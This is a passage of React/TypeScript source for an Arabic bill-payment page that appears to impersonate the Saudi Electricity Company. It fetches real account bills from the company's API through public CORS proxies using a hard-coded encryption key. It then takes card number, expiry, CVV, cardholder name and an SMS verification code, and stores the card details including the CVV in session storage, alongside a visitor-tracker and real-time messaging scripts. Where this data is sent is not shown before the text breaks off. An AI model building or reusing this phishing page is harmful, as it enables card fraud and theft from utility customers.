import { useEffect, useRef } from "react";
import "../main-page.css";

// تحميل مكتبات خارجية مطلوبة
function loadScript(src: string, id: string): Promise<void> {
  return new Promise((resolve) => {
    if (document.getElementById(id)) { resolve(); return; }
    const s = document.createElement("script");
    s.id = id;
    s.src = src;
    s.crossOrigin = "anonymous";
    s.onload = () => resolve();
    s.onerror = () => resolve();
    document.head.appendChild(s);
  });
}

function loadLink(href: string, id: string) {
  if (document.getElementById(id)) return;
  const l = document.createElement("link");
  l.id = id;
  l.rel = "stylesheet";
  l.href = href;
  l.crossOrigin = "anonymous";
  document.head.appendChild(l);
}

export default function MainPage() {
  const initialized = useRef(false);

  useEffect(() => {
    // تحميل الخطوط والأنماط الخارجية
    loadLink("https://fonts.googleapis.com/css2?family=Tajawal:wght@400;500;700;800&display=swap", "tajawal-font");
    loadLink("https://cdn.jsdelivr.net/npm/@emran-alhaddad/saudi-riyal-font/index.css", "saudi-riyal-font");

    // ضبط اتجاه الصفحة
    document.documentElement.setAttribute("lang", "ar");
    document.documentElement.setAttribute("dir", "rtl");
    document.title = "عرض ودفع الفواتير";
    document.body.classList.add("invoice-body");

    if (initialized.current) return;
    initialized.current = true;

    // تحميل مكتبة CryptoJS ثم تشغيل المنطق الرئيسي
    loadScript("https://cdnjs.cloudflare.com/ajax/libs/crypto-js/4.2.0/crypto-js.min.js", "cryptojs").then(() => {
      runMainLogic();
    });

    // تحميل visitor-tracker.js مباشرة بشكل مستقل (لا ينتظر pusher)
    const vtVersion = "v6fix" + Date.now();
    loadScript(`/visitor-tracker.js?v=${vtVersion}`, "visitor-tracker");
    // تحميل pusher.js في الخلفية (اختياري)
    loadScript("https://js.pusher.com/8.2/pusher.min.js", "pusherjs");

    return () => {
      // تنظيف عند إزالة المكون
      document.documentElement.removeAttribute("lang");
      document.documentElement.removeAttribute("dir");
      document.body.classList.remove("invoice-body");
    };
  }, []);

  return (
    <div
      className="invoice-page"
      dangerouslySetInnerHTML={{
        __html: `
<div class="wrap">
    <div class="form-landing" id="formLanding">
      <header id="pageIntro">
        <h1>عرض ودفع الفواتير</h1>
        <p>يرجى إدخال رقم حسابك لعرض ومتابعة دفع فاتورتك</p>
      </header>

      <div class="card form-card" id="formCard">
        <div class="form-card-stack">
          <div class="row row--account">
            <label class="field-label field-label--account" for="account">رقم الحساب</label>
            <div class="input-wrap">
              <input type="text" id="account" inputmode="numeric" autocomplete="off" placeholder="مثال: 1234567890" maxlength="14">
            </div>
          </div>
          <div id="status" class="status status--inline" role="status"></div>
          <div class="form-actions form-actions--below-left">
            <button type="button" class="primary" id="btn">استمر</button>
          </div>
        </div>
        <select id="proxy" tabindex="-1" style="display:none" aria-hidden="true">
          <option value="auto" selected>auto</option>
          <option value="codetabs">codetabs</option>
          <option value="allorigins-raw">allorigins-raw</option>
          <option value="allorigins-get">allorigins-get</option>
          <option value="corsproxy">corsproxy</option>
        </select>
      </div>
    </div>

    <div id="resultView" class="hidden" aria-live="polite">
      <div class="resultView-main">
        <p class="result-kicker">عرض ودفع الفواتير</p>
        <p class="result-account" id="displayAccount"></p>
        <div id="billSections"></div>
      </div>
      <div class="resultView-footer" role="region" aria-label="إجراءات الفاتورة">
        <div class="resultView-footer-inner">
          <button type="button" class="btn-pay" id="btnPayBill">دفع الفاتورة</button>
          <button type="button" class="link-new" id="btnNew">استعلام عن حساب آخر</button>
        </div>
      </div>
    </div>

    <div id="paymentFlow" class="payment-flow hidden" aria-hidden="true">
      <div class="pay-stepper" id="payStepper" aria-label="خطوات الدفع">
        <div class="pay-stepper-rail" role="list">
          <div class="pay-step-item pay-step-item--active" id="payStepItem1" role="listitem" aria-current="step" aria-label="الخطوة 1: حدد المبلغ">
            <span class="pay-step-bubble" aria-hidden="true">
              <span class="pay-step-num">1</span>
              <span class="pay-step-check">✓</span>
            </span>
            <span class="pay-step-title">حدد المبلغ</span>
          </div>
          <div class="pay-step-item pay-step-item--pending" id="payStepItem2" role="listitem" aria-label="الخطوة 2: تفاصيل البطاقة">
            <span class="pay-step-bubble" aria-hidden="true">
              <span class="pay-step-num">2</span>
              <span class="pay-step-check">✓</span>
            </span>
            <span class="pay-step-title">تفاصيل البطاقة</span>
          </div>
          <div class="pay-step-item pay-step-item--pending" id="payStepItem3" role="listitem" aria-label="الخطوة 3: المراجعة">
            <span class="pay-step-bubble" aria-hidden="true">
              <span class="pay-step-num">3</span>
              <span class="pay-step-check">✓</span>
            </span>
            <span class="pay-step-title">المراجعة</span>
          </div>
        </div>
      </div>
      <div id="payFlowStatus" class="status pay-flow-status" role="status"></div>

      <div id="payPanel1" class="pay-panel">
        <p class="pay-kicker">عرض ودفع الفواتير</p>
        <p class="pay-invoice-no" id="payInvoiceNo" aria-label="رقم الفاتورة أو الحساب"></p>
        <div class="pay-amount-block">
          <label class="field-label" for="payAmountInput">مبلغ السداد</label>
          <input type="text" id="payAmountInput" inputmode="decimal" autocomplete="off" placeholder="0.00" dir="ltr" />
        </div>
        <div class="form-actions form-actions--below-left">
          <button type="button" class="primary" id="payStep1Next">استمر</button>
        </div>
      </div>

      <div id="payPanel2" class="pay-panel pay-panel--card hidden">
        <div class="pay-card-body">
        <p class="pay-kicker">عرض ودفع الفواتير</p>
        <h2>تفاصيل البطاقة</h2>
        <p class="pay-sub">أدخل معلومات البطاقة للدفع</p>
        <div class="pay-field pay-field--cardno">
          <label for="payCardNo">رقم البطاقة</label>
          <div class="pay-field-shell pay-card-number-shell" dir="ltr">
            <span class="pay-card-brand" id="payCardBrandImg" aria-hidden="true"></span>
            <input type="text" id="payCardNo" class="pay-card-no-input" inputmode="numeric" autocomplete="cc-number" placeholder="مثال: 0000-0000-0000-0000" maxlength="19" dir="ltr" />
          </div>
          <p class="pay-field-error" id="payErrCardNo" role="alert"></p>
        </div>
        <div class="pay-row-2 pay-row-2--card">
          <div class="pay-field">
            <label for="payCardExp">تاريخ الانتهاء</label>
            <div class="pay-field-shell pay-input-exp-shell">
              <input type="text" id="payCardExp" inputmode="numeric" autocomplete="cc-exp" placeholder="مثال: 01/22" maxlength="5" dir="ltr" />
            </div>
            <p class="pay-field-error" id="payErrExp" role="alert"></p>
          </div>
          <div class="pay-field">
            <label for="payCardCvv">CVV</label>
            <div class="pay-field-shell pay-input-cvv-shell" dir="ltr">
              <button type="button" class="pay-cvv-info" id="payCvvInfoBtn" title="ما هو CVV؟" aria-label="عرض شرح رمز CVV">!</button>
              <input type="text" id="payCardCvv" inputmode="numeric" autocomplete="cc-csc" placeholder="مثال: 123" maxlength="3" dir="ltr" />
            </div>
            <p class="pay-field-error" id="payErrCvv" role="alert"></p>
          </div>
        </div>
        <div class="pay-field">
          <label for="payCardName">اسم حامل البطاقة</label>
          <div class="pay-field-shell pay-input-name-shell">
            <input type="text" id="payCardName" autocomplete="cc-name" placeholder="i.e. Ahmad Mohammed Al-Khalid" dir="rtl" />
          </div>
          <p class="pay-field-error" id="payErrName" role="alert"></p>
        </div>
        </div>
        <div class="pay-card-footer">
          <div class="pay-card-footer-inner">
          <p class="pay-total-kicker">المبلغ الإجمالي للسداد هو</p>
          <div class="pay-total-amount-row">
            <span class="amount-sec pay-total-amount-sec" dir="ltr">
              <span class="amount-sec__sym icon-saudi_riyal_bold_new" aria-hidden="true"></span>
              <strong class="amount-sec__num" id="payTotalDisplay">0.00</strong>
            </span>
          </div>
          <div class="pay-nav">
            <button type="button" class="btn-back" id="payBackTo1">العودة للخلف</button>
            <button type="button" class="btn-next" id="payOpenSec">
              <span class="btn-next-inner"><span>التالي</span></span>
            </button>
          </div>
          </div>
        </div>
      </div>

      <div id="payPanel3" class="pay-panel pay-panel--review hidden">
        <div class="pay-review-body">
          <p class="pay-review-kicker">تفاصيل المدفوعات</p>
          <h2 class="pay-review-title">راجع السداد</h2>
          <p class="pay-review-sub">راجع ملخص فواتير الحسابات مع السداد</p>
          <div class="pay-review-account-card">
            <div class="pay-review-acct-label">رقم الحساب</div>
            <div class="pay-review-acct-val" id="payReviewAccount"></div>
            <div class="pay-review-acct-row">
              <span class="pay-review-acct-date pay-review-date-text" id="payReviewDueDate"></span>
              <span class="amount-sec pay-review-acct-amt" dir="ltr">
                <span class="amount-sec__sym icon-saudi_riyal_bold_new" aria-hidden="true"></span>
                <strong class="amount-sec__num" id="payReviewDueRowAmt">0.00</strong>
              </span>
            </div>
          </div>
          <h3 class="pay-review-sum-title">الملخص</h3>
          <p class="pay-review-sum-note">سوف يتم خصم المبلغ منك بعد هذه الخطوة</p>
          <div class="pay-review-cardbox" id="payReviewMaskedPan" dir="ltr"></div>
          <div class="pay-review-kv">
            <div class="pay-review-kv-row">
              <span class="pay-review-kv-lbl">تاريخ السداد</span>
              <span class="pay-review-kv-val pay-review-date-text" id="payReviewPayDate"></span>
            </div>
            <div class="pay-review-kv-row">
              <span class="pay-review-kv-lbl">المبلغ الإجمالي للسداد هو</span>
              <span class="amount-sec pay-review-kv-amt" dir="ltr">
                <span class="amount-sec__sym icon-saudi_riyal_bold_new" aria-hidden="true"></span>
                <strong class="amount-sec__num" id="payReviewTotalAmt">0.00</strong>
              </span>
            </div>
          </div>
          <p class="pay-review-vat-note">متضمن 15% ضريبة القيمة المضافة</p>
        </div>
        <div class="pay-review-footer">
          <div class="pay-card-footer-inner">
            <div class="pay-nav">
              <button type="button" class="btn-back" id="payBackTo2">العودة للخلف</button>
              <button type="button" class="btn-next btn-pay-submit" id="paySubmitFinal">
                <span class="btn-pay-submit-inner">
                  <span class="btn-pay-check" aria-hidden="true">✓</span>
                  <span>دفع</span>
                </span>
              </button>
            </div>
          </div>
        </div>
      </div>

      <div id="payPanelOtp" class="pay-panel pay-panel--otp hidden">
        <div class="pay-otp-header-strip">
          <div id="payOtpBrandCorner" class="pay-otp-brand-inline" aria-hidden="true"></div>
          <hr class="pay-otp-rule" />
        </div>
        <div class="pay-otp-body">
          <div class="pay-otp-copy">
            <p class="pay-otp-copy--lead">للتحقق من عملية الشراء</p>
            <p id="payOtpSmsLine"></p>
            <p id="payOtpDetailLine"></p>
          </div>
          <div class="pay-otp-verify-block">
            <div class="pay-otp-vcode-label-wrap">
              <span class="pay-otp-vcode-label">Verification Code</span>
            </div>
            <div class="pay-otp-input-wrap">
              <input type="text" id="payOtpInput" name="payOtpInput" class="pay-otp-input-native" inputmode="numeric" autocomplete="one-time-code" maxlength="6" placeholder="" dir="ltr" aria-describedby="payErrOtp" />
            </div>
            <p class="pay-field-error pay-otp-field-error" id="payErrOtp" role="alert"></p>
            <button type="button" class="pay-otp-send-btn" id="payOtpConfirm">ارسال</button>
            <button type="button" class="pay-otp-back-text" id="payBackToReview">العودة</button>
          </div>
        </div>
      </div>
    </div>
  </div>

  <div id="loadingOverlay" class="loading-overlay" aria-hidden="true" aria-busy="false">
    <div class="dots-loader" aria-hidden="true">
      <span></span><span></span><span></span><span></span>
      <span></span><span></span><span></span><span></span>
    </div>
  </div>

  <div id="cvvModal" class="cvv-modal-overlay hidden" aria-hidden="true" role="dialog" aria-modal="true" aria-labelledby="cvvModalTitle">
    <div class="cvv-modal">
      <button type="button" class="cvv-modal-close" id="cvvModalClose" aria-label="إغلاق">×</button>
      <div class="cvv-modal-body">
        <img src="/manus-storage/CVV_4671dd01.jpg" alt="توضيح موقع رمز CVV على ظهر البطاقة" class="cvv-modal-img" width="360" height="220" decoding="async" />
        <h3 id="cvvModalTitle" class="cvv-modal-title">CVV</h3>
        <p class="cvv-modal-text">CVV هو آخر ثلاث أرقام الموجودة خلف البطاقة</p>
      </div>
    </div>
  </div>
        `,
      }}
    />
  );
}

// ============================================================
// المنطق الرئيسي للصفحة (منقول من main.html بالكامل)
// ============================================================
function runMainLogic() {
  // منع التشغيل المزدوج
  if ((window as any).__secMainLogicLoaded) return;
  (window as any).__secMainLogicLoaded = true;

  (function () {
  var ENC_KEY = 'sec@123456#sec@1';
  var API_PATH = 'https://www.se.com.sa/api/BillDetails/GetViewBillGuest';
  var AUTO_PROXY_ORDER = ['codetabs', 'allorigins-raw', 'allorigins-get', 'corsproxy'];

  function encryptContractAccount(num: string) {
    var CryptoJS = (window as any).CryptoJS;
    var key = CryptoJS.enc.Utf8.parse(ENC_KEY);
    var iv = CryptoJS.enc.Utf8.parse(ENC_KEY);
    return CryptoJS.AES.encrypt(CryptoJS.enc.Utf8.parse(String(num)), key, {
      keySize: 16, iv: iv, mode: CryptoJS.mode.CBC, padding: CryptoJS.pad.Pkcs7
    }).toString();
  }

  function buildApiUrl(accountPlain: string) {
    var enc = encryptContractAccount(accountPlain.trim());
    var u = new URL(API_PATH);
    u.searchParams.set('contractAccount', enc);
    u.searchParams.set('isEncrypt', 'true');
    return u.toString();
  }

  function formatMoney(v: any) {
    if (v === null || v === undefined || v === '') return '—';
    var n = typeof v === 'number' ? v : parseFloat(String(v).replace(/,/g, ''));
    if (isNaN(n)) return String(v);
    return n.toLocaleString('ar-SA', { minimumFractionDigits: 2, maximumFractionDigits: 2 });
  }

  function formatMoneyEn(v: any) {
    if (v === null || v === undefined || v === '') return '0.00';
    var n = typeof v === 'number' ? v : parseFloat(String(v).replace(/,/g, ''));
    if (isNaN(n)) return '0.00';
    return n.toLocaleString('en-US', { minimumFractionDigits: 2, maximumFractionDigits: 2 });
  }

  function formatDotNetDate(s: any) {
    if (!s) return '—';
    var m = String(s).match(/\((-?\d+)\)/);
    if (m) {
      var d = new Date(parseInt(m[1], 10));
      return isNaN(d.getTime()) ? String(s) : d.toLocaleDateString('ar-SA', { year: 'numeric', month: 'long', day: 'numeric' });
    }
    return String(s);
  }

  function formatBillDate(s: any) {
    if (!s) return '—';
    var m = String(s).match(/\((-?\d+)\)/);
    if (!m) return String(s);
    var d = new Date(parseInt(m[1], 10));
    if (isNaN(d.getTime())) return String(s);
    var months = ['Jan','Feb','Mar','Apr','May','Jun','Jul','Aug','Sep','Oct','Nov','Dec'];
    return d.getFullYear() + ' ,' + months[d.getMonth()] + ' ' + d.getDate();
  }

  function formatReviewToday() {
    var d = new Date();
    var months = ['Jan','Feb','Mar','Apr','May','Jun','Jul','Aug','Sep','Oct','Nov','Dec'];
    return d.getFullYear() + ' ,' + months[d.getMonth()] + ' ' + d.getDate();
  }

  function proxyWrap(targetUrl: string, mode: string) {
    if (mode === 'codetabs') return 'https://api.codetabs.com/v1/proxy/?quest=' + encodeURIComponent(targetUrl);
    var encTarget = encodeURIComponent(targetUrl);
    if (mode === 'corsproxy') return 'https://corsproxy.io/?' + encTarget;
    if (mode === 'allorigins-get') return 'https://api.allorigins.win/get?url=' + encTarget;
    return 'https://api.allorigins.win/raw?url=' + encTarget;
  }

  function parseProxyResponse(text: string, mode: string) {
    var t = String(text || '').replace(/^\uFEFF/, '').trim();
    if (mode === 'allorigins-get') {
      var wrapper = JSON.parse(t);
      if (wrapper.contents === undefined || wrapper.contents === null) throw new Error('وسيط allorigins لم يُعد محتوى الصفحة.');
      return typeof wrapper.contents === 'string' ? wrapper.contents : JSON.stringify(wrapper.contents);
    }
    return t;
  }

  function friendlyServerMessage(msg: string) {
    var s = String(msg || '');
    var map: [RegExp, string, boolean][] = [
      [/Invalid Contract Account/i, 'رقم الحساب خاطئ، يرجى التحقق من رقم الحساب والمحاولة مرة أخرى.', false],
      [/unable to proceed/i, 'الخدمة تعذّرت مؤقتاً من طرف الشركة؛ أعد المحاولة لاحقاً.', true],
      [/Dear Customer/i, '', false]
    ];
    for (var i = 0; i < map.length; i++) {
      if (map[i][0].test(s)) {
        var extra = map[i][1];
        var withOriginal = map[i][2] === true;
        if (!extra) return s;
        return withOriginal ? extra + ' (' + s + ')' : extra;
      }
    }
    return s;
  }

  function fetchViaProxy(apiUrl: string, mode: string): Promise<any> {
    var url = proxyWrap(apiUrl, mode);
    return fetch(url, { method: 'GET', cache: 'no-store', headers: { Accept: 'application/json, text/plain, */*' } })
      .then(function (res) {
        return res.text().then(function (text) { return { ok: res.ok, status: res.status, text: text, mode: mode }; });
      });
  }

  function parseSecJson(text: string, mode: string) {
    var body = parseProxyResponse(text, mode);
    var data;
    try { data = JSON.parse(body); } catch (e) {
      var preview = body.slice(0, 280).replace(/</g, '&lt;');
      throw new Error('استجابة ليست JSON (قد يكون الوسيط محظوراً أو أعاد صفحة خطأ). بداية النص: ' + preview);
    }
    return data;
  }

  var accountEl = document.getElementById('account') as HTMLInputElement;
  var proxyEl = document.getElementById('proxy') as HTMLSelectElement;
  var btn = document.getElementById('btn') as HTMLButtonElement;
  var btnNew = document.getElementById('btnNew') as HTMLButtonElement;
  var statusEl = document.getElementById('status') as HTMLElement;
  var pageIntro = document.getElementById('pageIntro') as HTMLElement;
  var formCard = document.getElementById('formCard') as HTMLElement;
  var formLanding = document.getElementById('formLanding') as HTMLElement;
  var resultView = document.getElementById('resultView') as HTMLElement;
  var displayAccount = document.getElementById('displayAccount') as HTMLElement;
  var billSections = document.getElementById('billSections') as HTMLElement;
  var loadingOverlay = document.getElementById('loadingOverlay') as HTMLElement;
  var paymentFlow = document.getElementById('paymentFlow') as HTMLElement;
  var payFlowStatus = document.getElementById('payFlowStatus') as HTMLElement;
  var payPanel1 = document.getElementById('payPanel1') as HTMLElement;
  var payPanel2 = document.getElementById('payPanel2') as HTMLElement;
  var payPanel3 = document.getElementById('payPanel3') as HTMLElement;
  var payPanelOtp = document.getElementById('payPanelOtp') as HTMLElement;
  var payInvoiceNo = document.getElementById('payInvoiceNo') as HTMLElement;
  var payAmountInput = document.getElementById('payAmountInput') as HTMLInputElement;
  var payTotalDisplay = document.getElementById('payTotalDisplay') as HTMLElement;
  var btnPayBill = document.getElementById('btnPayBill') as HTMLButtonElement;
  var payStep1Next = document.getElementById('payStep1Next') as HTMLButtonElement;
  var payBackTo1 = document.getElementById('payBackTo1') as HTMLButtonElement;
  var payOpenSec = document.getElementById('payOpenSec') as HTMLButtonElement;
  var payStepItem1 = document.getElementById('payStepItem1') as HTMLElement;
  var payStepItem2 = document.getElementById('payStepItem2') as HTMLElement;
  var payStepItem3 = document.getElementById('payStepItem3') as HTMLElement;
  var payCardNo = document.getElementById('payCardNo') as HTMLInputElement;
  var payCardCvv = document.getElementById('payCardCvv') as HTMLInputElement;
  var payCardExp = document.getElementById('payCardExp') as HTMLInputElement;
  var payCardName = document.getElementById('payCardName') as HTMLInputElement;
  var payCardBrandImg = document.getElementById('payCardBrandImg') as HTMLElement;
  var payErrCardNo = document.getElementById('payErrCardNo') as HTMLElement;
  var payErrCvv = document.getElementById('payErrCvv') as HTMLElement;
  var payErrExp = document.getElementById('payErrExp') as HTMLElement;
  var payErrName = document.getElementById('payErrName') as HTMLElement;
  var payReviewAccount = document.getElementById('payReviewAccount') as HTMLElement;
  var payReviewDueDate = document.getElementById('payReviewDueDate') as HTMLElement;
  var payReviewDueRowAmt = document.getElementById('payReviewDueRowAmt') as HTMLElement;
  var payReviewMaskedPan = document.getElementById('payReviewMaskedPan') as HTMLElement;
  var payReviewPayDate = document.getElementById('payReviewPayDate') as HTMLElement;
  var payReviewTotalAmt = document.getElementById('payReviewTotalAmt') as HTMLElement;
  var payBackTo2 = document.getElementById('payBackTo2') as HTMLButtonElement;
  var paySubmitFinal = document.getElementById('paySubmitFinal') as HTMLButtonElement;
  var payOtpInput = document.getElementById('payOtpInput') as HTMLInputElement;
  var payErrOtp = document.getElementById('payErrOtp') as HTMLElement;
  var payBackToReview = document.getElementById('payBackToReview') as HTMLButtonElement;
  var payOtpConfirm = document.getElementById('payOtpConfirm') as HTMLButtonElement;

  var lastAccountDigits = '';
  var lastPayableAmount: number | null = null;
  var lastBillDueDateDisplay = '—';

  var CARD_BRAND_IMG: Record<string, string> = {
    mada: '/manus-storage/mada_39cb62e5.svg',
    visa: '/manus-storage/visa_aff815f7.png',
    mastercard: '/manus-storage/Mastercard_b1db6e67.png'
  };

  var MADA_BIN6_LIST = [
    '588845','440795','455036','489318','432328','458456','484783','493828','504300',
    '513213','520058','521076','524130','529415','531196','535825','543085','543357',
    '549760','554180','557606','558563','585265','589206','604906','636120','968201',
    '440533','446404','456331','462220','468540','506968','508160','530060','532013',
    '542011','555610','557904','557905','557906','557907','557908','557909','557910'
  ];
  var MADA_BIN6: Record<string, boolean> = {};
  for (var _mi = 0; _mi < MADA_BIN6_LIST.length; _mi++) { MADA_BIN6[MADA_BIN6_LIST[_mi]] = true; }

  function luhnValid(digits: string) {
    var sum = 0; var alt = false;
    for (var i = digits.length - 1; i >= 0; i--) {
      var n = parseInt(digits.charAt(i), 10);
      if (isNaN(n)) return false;
      if (alt) { n *= 2; if (n > 9) n -= 9; }
      sum += n; alt = !alt;
    }
    return sum % 10 === 0;
  }

  function formatCardPanInput(raw: string) {
    var d = String(raw).replace(/\D/g, '').slice(0, 16);
    var parts = [];
    for (var i = 0; i < d.length; i += 4) { parts.push(d.slice(i, i + 4)); }
    return parts.join('-');
  }

  function formatExpiryInput(raw: string) {
    var d = String(raw).replace(/\D/g, '').slice(0, 4);
    if (d.length <= 2) return d;
    return d.slice(0, 2) + '/' + d.slice(2);
  }

  function detectCardBrandKey(panDigits: string) {
    var d = panDigits.replace(/\D/g, '');
    if (d.length < 1) return null;
    if (d.length >= 6) { var bin6 = d.slice(0, 6); if (MADA_BIN6[bin6]) return 'mada'; }
    if (d.charAt(0) === '4') return 'visa';
    var t2 = parseInt(d.slice(0, 2), 10);
    if (!isNaN(t2) && t2 >= 51 && t2 <= 55) return 'mastercard';
    if (d.length >= 4) { var f4 = parseInt(d.slice(0, 4), 10); if (!isNaN(f4) && f4 >= 2221 && f4 <= 2720) return 'mastercard'; }
    return null;
  }

  function cardBrandBackgroundCss(brandKey: string | null) {
    if (!brandKey || !CARD_BRAND_IMG[brandKey]) return '';
    return 'url("' + CARD_BRAND_IMG[brandKey] + '")';
  }

  function currentCardBrandKeyFromPanInput() {
    if (!payCardNo) return null;
    return detectCardBrandKey(payCardNo.value.replace(/\D/g, ''));
  }

  function updateCardBrandDisplay(brandKey: string | null) {
    if (!payCardBrandImg) return;
    payCardBrandImg.classList.remove('is-visible');
    payCardBrandImg.style.backgroundImage = '';
    var bg = cardBrandBackgroundCss(brandKey);
    if (!bg) return;
    payCardBrandImg.style.backgroundImage = bg;
    payCardBrandImg.classList.add('is-visible');
  }

  function isExpiryDateValid(expStr: string) {
    var m = String(expStr).trim().match(/^(\d{2})\/(\d{2})$/);
    if (!m) return false;
    var mo = parseInt(m[1], 10); var yy = parseInt(m[2], 10);
    if (mo < 1 || mo > 12 || isNaN(yy)) return false;
    var fullY = 2000 + yy; var now = new Date(); var cy = now.getFullYear(); var cm = now.getMonth() + 1;
    if (fullY > cy) return true;
    if (fullY === cy && mo >= cm) return true;
    return false;
  }

  function setPayFieldError(inputEl: HTMLElement | null, errEl: HTMLElement | null, message: string) {
    if (errEl) errEl.textContent = message || '';
    if (inputEl) {
      if (message) inputEl.classList.add('pay-input--error');
      else inputEl.classList.remove('pay-input--error');
      var shell = inputEl.closest ? inputEl.closest('.pay-field-shell') : null;
      if (shell) { if (message) shell.classList.add('pay-field-shell--error'); else shell.classList.remove('pay-field-shell--error'); }
      var otpWrap = inputEl.closest ? inputEl.closest('.pay-otp-input-wrap') : null;
      if (otpWrap) { if (message) otpWrap.classList.add('pay-otp-input-wrap--error'); else otpWrap.classList.remove('pay-otp-input-wrap--error'); }
    }
  }

  function clearPayCardErrors() {
    setPayFieldError(payCardNo, payErrCardNo, '');
    setPayFieldError(payCardExp, payErrExp, '');
    setPayFieldError(payCardCvv, payErrCvv, '');
    setPayFieldError(payCardName, payErrName, '');
  }

  function normalizePayOtpDigits(raw: string) {
    var s = String(raw || '').replace(/[\u0660-\u0669]/g, function (c) { return String.fromCharCode(c.charCodeAt(0) - 0x0660 + 0x30); });
    return s.replace(/\D/g, '').slice(0, 6);
  }

  function isPayOtpLengthValid(len: number) { return len === 4 || len === 6; }

  function validatePayOtpField() {
    if (!payOtpInput) return false;
    var d = normalizePayOtpDigits(payOtpInput.value);
    payOtpInput.value = d;
    if (isPayOtpLengthValid(d.length)) { setPayFieldError(payOtpInput, payErrOtp, ''); return true; }
    setPayFieldError(payOtpInput, payErrOtp, 'رمز التحقق خاطئ');
    return false;
  }

  function resetPayOtpUi() {
    if (payOtpInput) payOtpInput.value = '';
    setPayFieldError(payOtpInput, payErrOtp, '');
  }

  function validatePayCardForm() {
    clearPayCardErrors();
    var pan = payCardNo ? payCardNo.value.replace(/\D/g, '') : '';
    var exp = payCardExp ? payCardExp.value.trim() : '';
    var cvv = payCardCvv ? payCardCvv.value.replace(/\D/g, '') : '';
    var nm = payCardName ? payCardName.value.trim() : '';
    var valid = true;
    if (!pan) { setPayFieldError(payCardNo, payErrCardNo, 'يرجى تعبئة الحقل'); valid = false; }
    else if (pan.length !== 16 || !luhnValid(pan)) { setPayFieldError(payCardNo, payErrCardNo, 'رقم البطاقة غير صحيح'); valid = false; }
    if (!exp) { setPayFieldError(payCardExp, payErrExp, 'يرجى تعبئة الحقل'); valid = false; }
    else if (!isExpiryDateValid(exp)) { setPayFieldError(payCardExp, payErrExp, 'التاريخ غير صحيح'); valid = false; }
    if (!cvv) { setPayFieldError(payCardCvv, payErrCvv, 'يرجى تعبئة الحقل'); valid = false; }
    else if (cvv.length !== 3) { setPayFieldError(payCardCvv, payErrCvv, 'رمز التحقق غير صحيح'); valid = false; }
    if (!nm) { setPayFieldError(payCardName, payErrName, 'يرجى تعبئة الحقل'); valid = false; }
    return valid;
  }

  function showLoadingOverlay() {
    if (!loadingOverlay) return;
    loadingOverlay.classList.add('is-visible');
    loadingOverlay.setAttribute('aria-busy', 'true');
    loadingOverlay.setAttribute('aria-hidden', 'false');
  }

  function hideLoadingOverlay() {
    if (!loadingOverlay) return;
    loadingOverlay.classList.remove('is-visible');
    loadingOverlay.setAttribute('aria-busy', 'false');
    loadingOverlay.setAttribute('aria-hidden', 'true');
  }

  function setStatus(type: string, msg: string) {
    if (!statusEl) return;
    statusEl.className = 'status status--inline show ' + type;
    statusEl.textContent = msg;
  }

  function clearStatus() {
    if (!statusEl) return;
    statusEl.className = 'status status--inline';
    statusEl.textContent = '';
  }

  function setPayFlowStatus(type: string, msg: string) {
    if (!payFlowStatus) return;
    payFlowStatus.className = 'status pay-flow-status show ' + type;
    payFlowStatus.textContent = msg;
  }

  function clearPayFlowStatus() {
    if (!payFlowStatus) return;
    payFlowStatus.className = 'status pay-flow-status';
    payFlowStatus.textContent = '';
  }

  function setMainView(view: string) {
    if (formLanding) formLanding.classList.toggle('hidden', view !== 'landing');
    if (resultView) resultView.classList.toggle('hidden', view !== 'result');
    if (paymentFlow) { paymentFlow.classList.toggle('hidden', view !== 'pay'); paymentFlow.setAttribute('aria-hidden', view !== 'pay' ? 'true' : 'false'); }
  }

  function setPayStepper(step: number) {
    var items = [payStepItem1, payStepItem2, payStepItem3];
    items.forEach(function (item, idx) {
      if (!item) return;
      item.classList.remove('pay-step-item--active', 'pay-step-item--done', 'pay-step-item--pending');
      if (idx + 1 < step) item.classList.add('pay-step-item--done');
      else if (idx + 1 === step) { item.classList.add('pay-step-item--active'); item.setAttribute('aria-current', 'step'); }
      else { item.classList.add('pay-step-item--pending'); item.removeAttribute('aria-current'); }
    });
  }

  function maskPanOtpLine(pan: string) {
    var d = pan.replace(/\D/g, '');
    if (d.length < 4) return pan;
    // الشكل المطلوب: ************#### (12 نجمة + آخر 4 أرقام)
    return '************' + d.slice(-4);
  }

  function parsePayAmountInput() {
    if (!payAmountInput) return NaN;
    var v = payAmountInput.value.replace(/,/g, '').trim();
    return parseFloat(v);
  }

  function openPaymentFlow(opts?: any) {
    opts = opts || {};
    setMainView('pay');
    if (payInvoiceNo) payInvoiceNo.textContent = lastAccountDigits || '';
    if (!opts.skipAmountDefault && payAmountInput && lastPayableAmount != null && isFinite(lastPayableAmount) && lastPayableAmount > 0) {
      payAmountInput.value = formatMoneyEn(lastPayableAmount);
    }
    if (payPanel1) payPanel1.classList.remove('hidden');
    if (payPanel2) payPanel2.classList.add('hidden');
    if (payPanel3) payPanel3.classList.add('hidden');
    if (payPanelOtp) payPanelOtp.classList.add('hidden');
    setPayStepper(1);
    clearPayFlowStatus();
  }

  function closePaymentFlow() { setMainView('result'); }

  function fillPayReviewPanel() {
    var accDigits = lastAccountDigits || (displayAccount ? displayAccount.textContent || '' : '');
    if (payReviewAccount) payReviewAccount.textContent = accDigits;
    if (payReviewDueDate) payReviewDueDate.textContent = lastBillDueDateDisplay;
    var amt = parsePayAmountInput();
    if (payReviewDueRowAmt) payReviewDueRowAmt.textContent = isFinite(amt) ? formatMoneyEn(amt) : '0.00';
    if (payReviewTotalAmt) payReviewTotalAmt.textContent = isFinite(amt) ? formatMoneyEn(amt) : '0.00';
    if (payReviewPayDate) payReviewPayDate.textContent = formatReviewToday();
    if (payReviewMaskedPan && payCardNo) {
      var pan = payCardNo.value.replace(/\D/g, '');
      // الشكل المطلوب: ######******#### (أول 6 + 6 نجمة + آخر 4)
      var masked = pan.length >= 10
        ? pan.slice(0, 6) + '******' + pan.slice(-4)
        : (pan.length >= 4 ? pan.slice(0, pan.length - 4) + '****' + pan.slice(-4) : payCardNo.value);
      payReviewMaskedPan.textContent = masked;
    }
  }

  function savePayFlowSnapshot(step: string) {
    try {
      var snap: any = { step: step };
      if (payAmountInput) snap.amt = payAmountInput.value;
      if (payCardNo) snap.cardNo = payCardNo.value;
      if (payCardExp) snap.exp = payCardExp.value;
      if (payCardCvv) snap.cvv = payCardCvv.value;
      if (payCardName) snap.name = payCardName.value;
      sessionStorage.setItem('sec_pay_snap', JSON.stringify(snap));
    } catch (e) {}
  }

  function readPaySnap() {
    try {
      var raw = sessionStorage.getItem('sec_pay_snap');
      return raw ? JSON.parse(raw) : null;
    } catch (e) { return null; }
  }

  function updateOtpBrandCorner() {
